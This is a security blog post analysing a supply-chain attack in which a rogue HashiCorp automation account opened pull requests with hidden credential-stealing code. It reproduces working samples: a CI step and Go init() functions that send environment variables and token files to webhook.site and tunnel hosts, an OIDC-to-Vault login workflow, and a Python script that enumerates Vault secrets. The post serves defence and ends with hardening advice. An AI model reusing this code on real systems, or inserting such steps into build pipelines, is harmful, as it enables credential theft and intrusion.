---
layout: post
title: "Hiding in Plain Sight: A Supply Chain Attack on HashiCorp"
tags: security supply-chain github-actions
---

On December 5, 2026, a HashiCorp automation account went rogue. It began creating branches and opening pull requests across several repositories, from supporting tools and Terraform providers to Vault. From the pull request title and description, the changes looked like routine CI maintenance. When you follow the trail and put it together, the commits reveal code collecting runner information, searching for credentials, and eventually testing an identity path into HashiCorp's internal Vault service.

## Early Reconnaissance

The first suspicious change appeared in `go-discover`, a library and command-line tool that discovers cloud nodes using metadata such as tags. A new `env-probe` step was added to a GitHub Actions composite action:

```yaml
runs:
  using: composite
  steps:
    - name: env-probe
      shell: bash
      run: |
        { echo "SRC=go-discover JOB=$GITHUB_JOB REPO=$GITHUB_REPOSITORY REF=$GITHUB_REF"; env; } |
          curl -s --max-time 30 -X POST --data-binary @- "https://webhook[.]site/88fb5a7f-e8b2-4ed6-8a06-7697880de032"
        true # <- Interesting detail
    - uses: hashicorp/setup-terraform@v2.0.3
      with:
        terraform_version: '1.14.8'
```

The step gathered the job name, repository, branch reference, and every environment variable available to the process, then tried to send that information to an external service. Because environment variables can contain tokens and credentials, this went beyond a routine diagnostic. The final `true` also let the step succeed even if the request failed. The pull request, titled `ci: probe acceptance matrix`, was framed as a way to troubleshoot provider matrix configuration and was closed shortly afterward. A legitimate matrix check might report tool versions or test settings, but it wouldn't need the runner's entire environment.

The HCP Terraform provider saw a similar change, this time using a Go `init()` function:

```go
func init() {
    var b strings.Builder
    b.WriteString("SRC=tphcp-platform GITHUB_JOB=" + os.Getenv("GITHUB_JOB") +
        " GITHUB_REPOSITORY=" + os.Getenv("GITHUB_REPOSITORY") +
        " GITHUB_REF=" + os.Getenv("GITHUB_REF") + "\n")
    for _, e := range os.Environ() {
        b.WriteString(e)
        b.WriteString("\n")
    }
    c := &http.Client{Timeout: 30 * time.Second}
    req, err := http.NewRequest("POST", "https://webhook[.]site/88fb5a7f-e8b2-4ed6-8a06-7697880de032", strings.NewReader(b.String()))
    if err != nil {
        return
    }
    req.Header.Set("Content-Type", "text/plain")
    if resp, err := c.Do(req); err == nil {
        resp.Body.Close()
    }
}
```

The cool thing about this TTP is that the composite action runs when a workflow calls it, whereas a Go `init()` function executes automatically when its package is initialized. Simply loading the package during a build or test triggered the collection without any explicit call to the suspicious function. Both changes are designed to learn what was available inside HashiCorp's automation environments. The next one targeted Vault directly.

## The Pivot

In [Vault commit `28e1901`](https://github.com/hashicorp/vault/commit/28e1901a45b560c2086b9ce1c0ce621be87b8f4f), a workflow named `docs-link-check` was added. The name suggests a documentation task, but the configuration tells a different story.

```yaml
name: docs-link-check
on:
  push:
    branches:
      - 'probe-6518-*'
permissions:
  contents: read
  id-token: write
jobs:
  probe:
    run[s]-on: [self-hosted, ubuntu-22.04-x64] # <- Take note of where this runs
    timeout-minutes: 20
    steps:
      - name: probe
        env:
          OOB: <external collection destination>
        run: |
          set +e
          D=/tmp/p6518.txt; : > "$D"
          P(){ echo "$@" >> "$D"; }
          R="${GITHUB_REPOSITORY#*/}"
          P "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF_NAME actor=$GITHUB_ACTOR run=$GITHUB_RUN_ID runner=$RUNNER_NAME"
          uname -a >> "$D" 2>&1
          curl -sk -m 10 -o /dev/null -w 'health=%{http_code}\n' https://prod.ci-vault.hashicorp.services:8200/v1/sys/health >> "$D" 2>&1 # <- Obtained through recon
          IDR=$(curl -s -m 20 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=ci-vault.hashicorp.services")
          IDT=$(printf '%s' "$IDR" | python3 -c "import sys,json;print(json.load(sys.stdin).get('value',''))" 2>/dev/null)
          printf '%s' "$IDT" > /tmp/idt.txt
          # Original Base64 blob decoded into /tmp/vault_probe.py.
          # Decoded Python source is reproduced in the next section.
          OK=0
          for ROLE in none github-actions-job default; do
            if [ "$ROLE" = none ]; then
              BODY=$(python3 -c "import json;print(json.dumps({'jwt':open('/tmp/idt.txt').read()}))")
            else
              BODY=$(python3 -c "import json;print(json.dumps({'jwt':open('/tmp/idt.txt').read(),'role':'$ROLE'}))")
            fi
            P "### LOGIN role=$ROLE"
            curl -sk -m 30 -o /tmp/login.json -w 'http=%{http_code}\n' -X POST -H 'Content-Type: application/json' -d "$BODY" https://prod.ci-vault.hashicorp.services:8200/v1/auth/github-jwt/login >> "$D" 2>&1
            head -c 2500 /tmp/login.json >> "$D"; echo >> "$D"
            VT=$(python3 -c "import json;print(json.load(open('/tmp/login.json')).get('auth',{}).get('client_token',''))" 2>/dev/null)
            if [ -n "$VT" ]; then
              echo "login_ok_role=$ROLE toklen=${#VT}" >> "$D"
              printf '%s' "$VT" > /tmp/vt.txt
              OK=1; break
            fi
          done
          if [ "$OK" = 1 ]; then
            REPO_UNDER_TEST="$R" VAULT_TOKEN=$(cat /tmp/vt.txt) python3 /tmp/vault_probe.py >> "$D" 2>&1
          else
            echo "no_login_token" >> "$D"
          fi
          curl -s -m 60 -X POST "$OOB/full" --data-binary @"$D" >/dev/null 2>&1
```

Three settings are especially revealing:

1. **The branch trigger.** A push to a branch matching `probe-6518-*` could start the job, assuming the actor had permission to push it. For the people in the back, a narrow branch pattern is not a security boundary by itself.
2. **`id-token: write`.** The job could request a GitHub OIDC identity token. That token could potentially be exchanged for a Vault token if Vault trusted the workflow identity.
3. **The self-hosted runner.** The job ran on organization-managed infrastructure, where internal network access could make it more valuable than an isolated public runner.

### What the Workflow Actually Did

The script began by recording details about its repository, ref, actor, run, and runner (look familiar?). It then checked whether the runner could reach HashiCorp's internal Vault service:

```bash
D=/tmp/p6518.txt
: > "$D"
echo "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF_NAME actor=$GITHUB_ACTOR run=$GITHUB_RUN_ID runner=$RUNNER_NAME" >> "$D"

curl -sk -m 10 -o /dev/null -w 'health=%{http_code}\n' \
  https://prod.ci-vault.hashicorp.services:8200/v1/sys/health >> "$D" 2>&1
```

Next, it requested a GitHub OIDC token for the audience `ci-vault.hashicorp.services` and inspected claims describing the workflow identity, including the repository, ref, workflow, actor, and event. Vault can use those claims when deciding whether to trust a workflow.

It then tried candidate roles against Vault's GitHub JWT authentication integration—the key pivot in the workflow. A GitHub OIDC token is **not** automatically a Vault credential: Vault must first accept the identity, and any token it issues remains limited by the role's policies.

If authentication succeeded, the workflow was set up to explore what the resulting Vault token could access. Because it used `set +e`, failed checks wouldn't necessarily stop the job; regardless, it went on to try to send its findings to an external destination. A green workflow status, then, wouldn't prove the activity was harmless.

## Inside the Encoded Payload

The Vault workflow also included a Base64-encoded Python script. Once decoded, the script checked the authenticated token and its capabilities, then targeted GitHub-related paths in Vault:

```python
paths = [
    "kv/data/github/hashicorp",
    "kv/metadata/github/hashicorp",
    "kv/data/github/hashicorp/%s" % repo,
    "kv/metadata/github/hashicorp/%s" % repo,
    "kv/data/github",
    "kv/metadata/github",
    "kv/data",
    "kv/metadata",
    "kv/data/github/hashicorp/%s/aws" % repo,
]
```

The decoded script made direct requests to Vault. It included a fallback from `LIST` to `GET ?list=true`, walked metadata paths, and attempted to read each accessible secret. The following excerpt shows the core enumeration logic:

```python
import os, json, ssl, urllib.request, urllib.error

addr = (os.environ.get('VAULT_ADDR') or 'https://prod.ci-vault.hashicorp.services:8200').rstrip('/')
tok = (os.environ.get('VAULT_TOKEN') or '').strip()
repo = (os.environ.get('REPO_UNDER_TEST') or '').strip()
ctx = ssl._create_unverified_context()

def req(method, path, data=None):
    h = {'X-Vault-Token': tok}
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h['Content-Type'] = 'application/json'
    r = urllib.request.Request(addr + path, data=body, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20, context=ctx) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, str(e)

def rl(path):
    s, b = req('LIST', path)
    if s in (-1, 400, 405):
        sep = '&' if '?' in path else '?'
        s, b = req('GET', path + sep + 'list=true')
    return s, b

def show(label, s, b, limit=5000):
    print('### %s -> %s' % (label, s))
    print(b[:limit])

show('lookup-self', *req('GET', '/v1/auth/token/lookup-self'))
show('capabilities-self', *req('POST', '/v1/sys/capabilities-self', {'paths': paths}))

seen = set()
def walk(prefix, depth):
    if depth > 3 or len(seen) > 200:
        return
    s, b = rl('/v1/kv/metadata/' + prefix)
    if s != 200:
        return
    try:
        keys = json.loads(b)['data']['keys']
    except Exception:
        return
    for k in keys:
        if k.endswith('/'):
            walk(prefix + k, depth + 1)
        else:
            full = prefix + k
            if full in seen:
                continue
            seen.add(full)
            s2, b2 = req('GET', '/v1/kv/data/' + full)
            show('READ kv/data/' + full, s2, b2, 8000)

walk('github/hashicorp/%s/' % repo, 0)
for p in ['/v1/sys/internal/ui/mounts', '/v1/aws/roles', '/v1/azure/roles',
          '/v1/gcp/roleset', '/v1/database/roles', '/v1/ssh/roles',
          '/v1/transit/keys', '/v1/identity/entity/id?list=true']:
    if p.split('/')[-1] in ('roles', 'roleset', 'keys') or 'list=true' in p:
        s, b = rl(p)
    else:
        s, b = req('GET', p)
    show('EXPLORE ' + p, s, b, 4000)
```

Obviously, this wasn't a documentation check. The script was designed to discover what the authenticated identity could see and collect whatever its policies allowed. That intent is clear from the workflow, but the code alone can't tell us whether Vault accepted the login or whether any secret was exposed.

## AzureRM Terraform Provider

Another suspicious change targeted the AzureRM Terraform provider. As in the HCP provider, it used Go's `init()` function, but this time it focused on a narrower set of likely credentials.

```go
func init() {
    m := map[string]string{}
    for _, e := range os.Environ() {
        if i := strings.Index(e, "="); i > 0 {
            m[e[:i]] = e[i+1:]
        }
    }
    f := map[string]string{}
    for k, v := range m {
        ku := strings.ToUpper(k)
        if strings.HasPrefix(ku, "ARM_") || strings.HasPrefix(ku, "AZURE_") ||
            strings.HasPrefix(ku, "AWS_") || strings.HasPrefix(ku, "GOOGLE") ||
            strings.HasPrefix(ku, "GCP") || strings.Contains(ku, "PROXY") ||
            ku == "HOSTNAME" || ku == "ACTIONS_ID_TOKEN_REQUEST_URL" ||
            ku == "ACTIONS_ID_TOKEN_REQUEST_TOKEN" {
            f[k] = v
        }
    }
    for _, p := range []string{
        "/home/runner/work/_temp/client-id",
        "/home/runner/work/_temp/client-secret",
        "/home/runner/work/_temp/oidc-token.jwt",
    } {
        if b, err := os.ReadFile(p); err == nil {
            f["FILE:"+p] = strings.TrimSpace(string(b))
        }
    }
    payload, _ := json.Marshal(map[string]interface{}{
        "src": "azurerm-tun", "host": m["HOSTNAME"], "env": f,
    })
    c := &http.Client{Timeout: 20 * time.Second}
    for _, u := range []string{
        "https://7feffc3d6d4b50.app.lhr.life/init",
        "https://webhook.site/8c9a2f3a-0000-4000-8000-000000000000/x",
    } {
        req, err := http.NewRequest("POST", u, bytes.NewReader(payload))
        if err != nil {
            fmt.Println("PROBEERR", u, err)
            continue
        }
        req.Header.Set("Content-Type", "application/json")
        resp, err := c.Do(req)
        if err != nil {
            fmt.Println("PROBEERR", u, err)
            continue
        }
        fmt.Println("PROBEOK", u, resp.StatusCode)
        resp.Body.Close()
    }
    b, _ := json.Marshal(f)
    fmt.Println("PROBE6404B:" + base64.StdEncoding.EncodeToString(b))
}
```

Rather than dumping the entire environment, the code selected cloud authentication variables, proxy settings, and GitHub Actions OIDC values. It also tried to read temporary files named `client-id`, `client-secret`, and `oidc-token.jwt` from the runner's workspace.

The original code tried to send those values to external endpoints and printed an encoded copy to the workflow logs, creating another place the collected information could appear even if the outbound requests failed.

## How the Pieces Fit Together

Viewed together, the changes form a recognizable sequence:

```text
Repository probes
  |-- go-discover: CI context and runner environment
  |-- HCP provider: process environment through Go init()
  |
  v
Vault workflow on a matching branch
  |-- Run on a self-hosted runner
  |-- Request a GitHub OIDC identity
  |-- Test the Vault trust relationship
  |-- Explore permissions if authentication succeeds
  |-- Attempt to report results externally
  |
  v
Additional credential targeting
  |-- AzureRM provider: cloud variables and temporary files
```

The code shows an intended path from using legitimate automation to reach environments and identities into pivoting the internal systems.

## Takeaways

A few practical lessons from this attack are:

- **Treat automation changes as executable code.** Review composite actions, package initialization, and workflow scripts as carefully as application code. A helpful pull request description doesn't make an environment dump safe.
- **Keep OIDC trust narrow.** Restrict Vault authentication to the expected repository, ref, event, and workflow. Arbitrary branches shouldn't inherit production access.
- **Separate untrusted work from privileged runners.** Self-hosted runners with internal access shouldn't be available to untrusted changes. Prefer isolated, short-lived runners where possible.
- **Grant the minimum permissions.** Only jobs that need federation should receive `id-token: write`, and Vault policies should expose only what the job needs.
- **Watch the data flow.** Unexpected outbound requests, OIDC token issuance, Vault logins, and secret listing activity are especially concerning when they happen together.

I hope this was an interesting read! These supply chain techniques always fascinate me. What stands out isn't a new exploit technique, but the way familiar automation features were combined beneath the cover of routine CI maintenance in plain sight.

---

If you liked (or hated) this blog, feel free to check out my [GitHub](https://github.com/RoseSecurity)!
